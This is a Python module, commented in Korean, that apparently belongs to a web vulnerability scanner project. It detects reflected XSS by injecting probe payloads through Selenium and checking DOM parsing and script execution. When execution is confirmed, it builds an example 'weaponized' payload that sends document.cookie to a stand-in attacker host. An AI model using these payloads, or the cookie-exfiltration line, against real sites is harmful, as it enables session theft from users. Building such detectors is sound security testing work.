"""반사형(Reflected) XSS 탐지기 (5주차).

주입한 페이로드가 응답에 어떻게 반영되는지 실제 브라우저(Selenium)로 확인한다.
단순히 문자열이 되돌아오는지가 아니라, 브라우저가 그것을 **실행 가능한 형태로
파싱/실행했는지**를 DOM 과 JS 실행 부작용으로 판정한다 (docs/vuln-scenarios.md 기준).

신호 3단계 (신뢰도 순):
  1. reflected-executed : 주입 스크립트가 실제로 실행됨 (window 마커 설정)  → 강력
  2. reflected-parsed   : 주입 태그가 DOM 요소로 파싱됨 (실행 전이지만 주입 성립) → 강함
  3. (escaped/미반영)    : 이스케이프되었거나 반영 안 됨 → 취약 아님, Finding 없음

alert() 대신 window 전역 마커를 쓰는 이유: 다이얼로그가 자동화를 멈추기 때문.
"""

from __future__ import annotations

import time
import uuid

from ..core.finding import VULN_XSS, Evidence, Finding
from ..core.urls import set_query_param
from .base import Detector, InjectionTarget


class XSSDetector(Detector):
    vuln_type = VULN_XSS

    def __init__(self, settle: float = 0.6) -> None:
        self.settle = settle  # 페이로드 반영 후 렌더링 대기(초)

    # --- 페이로드/마커 ------------------------------------------------------

    def _make_probe(self) -> tuple[str, str, str, str]:
        """고유 마커와 페이로드를 생성.

        반환: (marker, tag, exec_prop, payload)
        - tag        : 반영 시 DOM 요소로 파싱되는지 확인할 고유 태그명
        - exec_prop  : 스크립트 실행 시 설정될 window 속성명
        """
        marker = "xss" + uuid.uuid4().hex[:8]
        tag = "xp" + marker            # 예: xpxss1a2b3c4d
        exec_prop = "__" + marker      # 예: __xss1a2b3c4d
        # 다양한 컨텍스트를 깨고 나오기 위한 접두( "'> )+ 고유 태그 + 실행 프로브(img onerror)
        payload = (
            f"\"'><{tag}></{tag}>"
            f"<img src=x onerror=\"window.{exec_prop}='HIT'\">"
        )
        return marker, tag, exec_prop, payload

    # --- 탐지 ---------------------------------------------------------------

    def run(self, session, target: InjectionTarget) -> list[Finding]:
        marker, tag, exec_prop, payload = self._make_probe()

        try:
            if target.kind == "query":
                inject_url = set_query_param(target.url, target.param, payload)
                session.get(inject_url)
                where = inject_url
            elif target.kind == "form":
                where = self._submit_form(session, target, payload)
            else:
                return []
            if self.settle:
                time.sleep(self.settle)
        except Exception as exc:  # noqa: BLE001 - 개별 대상 실패는 기록만
            return [
                Finding(
                    vuln_type=self.vuln_type,
                    location={"url": target.url, "method": target.method, "param": target.param},
                    signal="error",
                    confidence=0.0,
                    evidence=Evidence(request=f"{target.method} {target.url} [{target.param}]",
                                      detail={"error": str(exc)[:200]}),
                )
            ]

        # 브라우저에게 직접 물어본다: 태그가 파싱됐나? 스크립트가 실행됐나?
        driver = session.driver
        try:
            parsed = driver.execute_script(
                f"return document.getElementsByTagName('{tag}').length;"
            )
            executed = driver.execute_script(f"return window.{exec_prop} || null;")
        except Exception:  # noqa: BLE001
            parsed, executed = 0, None

        src = driver.page_source or ""
        reflected_raw = marker in src

        # 신호 판정
        if executed == "HIT":
            signal, confidence = "reflected-executed", 0.95
        elif parsed and parsed > 0:
            signal, confidence = "reflected-parsed", 0.8
        else:
            # 반영 안 됐거나 이스케이프됨 → 취약 아님 (오탐 방지: Finding 없음)
            return []

        excerpt = self._excerpt(src, marker)
        # 완성형 PoC: XSS 는 curl 이 아니라 '브라우저에서 실행'되는 것이 재현이다.
        # 실행이 확인된 경우, 무기화(쿠키/토큰 외부 전송) 예시 페이로드를 함께 제시.
        complete_poc = None
        if executed == "HIT":
            weaponized = ("\"'><img src=x onerror=\""
                          "new Image().src='//ATTACKER.example/c?'+encodeURIComponent(document.cookie)\">")
            complete_poc = {
                "type": "xss",
                "browser_url": where,   # 이 URL 을 브라우저로 열면 주입 스크립트가 실행됨(실측)
                "weaponized": weaponized,
                "note": ("브라우저에서 위 URL 을 열면 주입 스크립트가 실행됨(실측: window 마커 HIT). "
                         "완성형 공격은 아래처럼 쿠키/세션 토큰을 공격자 서버로 전송한다."),
            }
        return [
            Finding(
                vuln_type=self.vuln_type,
                location={"url": target.url, "method": target.method, "param": target.param},
                signal=signal,
                confidence=confidence,
                evidence=Evidence(
                    request=f"{target.method} {where} [{target.param}]",
                    response_excerpt=excerpt,
                    detail={
                        "payload": payload,
                        "dom_parsed_count": parsed,
                        "script_executed": executed == "HIT",
                        "raw_reflected": reflected_raw,
                        **({"complete_poc": complete_poc} if complete_poc else {}),
                    },
                ),
                repro_steps=[
                    f"{target.param} 파라미터에 페이로드 주입: {payload}",
                    f"대상 로드: {where}",
                    "DOM 파싱/스크립트 실행 여부 확인 (window 마커 / getElementsByTagName)",
                ],
            )
        ]

    # --- 폼 주입 (best-effort) ---------------------------------------------

    def _submit_form(self, session, target: InjectionTarget, payload: str) -> str:
        from selenium.webdriver.common.by import By

        page = target.page_url or target.url
        session.get(page)
        driver = session.driver
        field = driver.find_element(By.NAME, target.param)
        field.clear()
        field.send_keys(payload)
        if target.submit_selector:
            driver.find_element(By.CSS_SELECTOR, target.submit_selector).click()
        else:
            # 제출 버튼 미지정 시 폼 자체를 제출
            driver.execute_script("arguments[0].form && arguments[0].form.submit();", field)
        return driver.current_url

    # --- 근거 발췌 ----------------------------------------------------------

    @staticmethod
    def _excerpt(src: str, marker: str, span: int = 80) -> str:
        idx = src.find(marker)
        if idx < 0:
            return ""
        start = max(0, idx - span)
        end = min(len(src), idx + len(marker) + span)
        return src[start:end].replace("\n", " ")
